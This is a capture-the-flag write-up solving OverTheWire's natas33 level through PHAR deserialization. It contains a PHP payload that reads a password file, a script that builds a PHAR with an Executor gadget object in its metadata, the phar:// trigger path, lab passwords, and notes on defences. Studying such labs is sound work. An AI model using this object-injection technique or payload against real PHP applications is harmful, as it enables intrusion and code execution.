INSTRUCTION:

http://natas33.natas.labs.overthewire.org
username: natas33   password: shoogeiGa2yee3de6Aex8uaXeech5eey
A file-upload form ("run your own code... if you can"). "View sourcecode" available. This is the LAST real challenge. Goal: natas34 password.

SOLUTION:

source: on upload it does an integrity dance with an Executor class, and crucially it runs a file operation (md5_file / similar) on a path I influence. there's a hidden "filename" field controlling where my upload is saved. the Executor class has a __destruct/__wakeup that include()s its $filename if its $signature checks out. the way in is PHAR DESERIALIZATION: any php file function (md5_file, file_exists, fopen...) called on a "phar://..." path will DESERIALIZE the metadata object stored inside that phar archive, triggering the magic methods on whatever class i put there. so i craft a phar whose metadata is a fully-formed Executor object pointing at my payload, then make the app touch it via phar://.

step 1, upload my payload, controlling the saved name via the hidden filename field, as runme.php:
  <?php echo file_get_contents("/etc/natas_webpass/natas34"); ?>

step 2, build a phar locally whose metadata is an Executor object with the right private props (filename -> runme.php, signature -> the value that passes the check). generate it (php -d phar.readonly=0):
  <?php
  class Executor{
      private $filename = "runme.php";
      private $signature = True;
      private $init = False;
  }
  $phar = new Phar('lemon.phar');
  $phar->startBuffering();
  $phar->addFromString('test.txt','text');
  $phar->setStub('<?php __HALT_COMPILER(); ?>');
  $phar->setMetadata(new Executor());        // <-- the object that gets deserialized
  $phar->stopBuffering();
  ?>

step 3, upload lemon.phar to the server. then re-trigger the upload/processing but set the hidden filename to a phar:// wrapper pointing at the uploaded archive:
  phar://lemon.phar/test.txt
when the app runs its file op on that path, php deserializes the Executor metadata, the magic method fires, runme.php is include()d and runs, printing:
shu5ouSu6eicielahhae0mohd4ui5uig

password for natas34:
shu5ouSu6eicielahhae0mohd4ui5uig

KNOWLEDGE:

PHAR deserialization: php's phar:// stream wrapper deserializes the archive's METADATA whenever ANY filesystem function touches a phar:// path, no explicit unserialize() call needed. so if an attacker can (a) upload a phar and (b) get the app to run a file function on a path they control, they get object injection for free, then exploit a gadget class (here Executor) exactly like natas26. defences: set phar.readonly=1, never pass user-controlled paths to file functions, and validate uploads so a polyglot phar (often disguised with image/other magic bytes) can't slip in.

------
that's natas33, the last real challenge. logging into natas34 just shows the "Congratulations, you reached the end... for now" page. done!
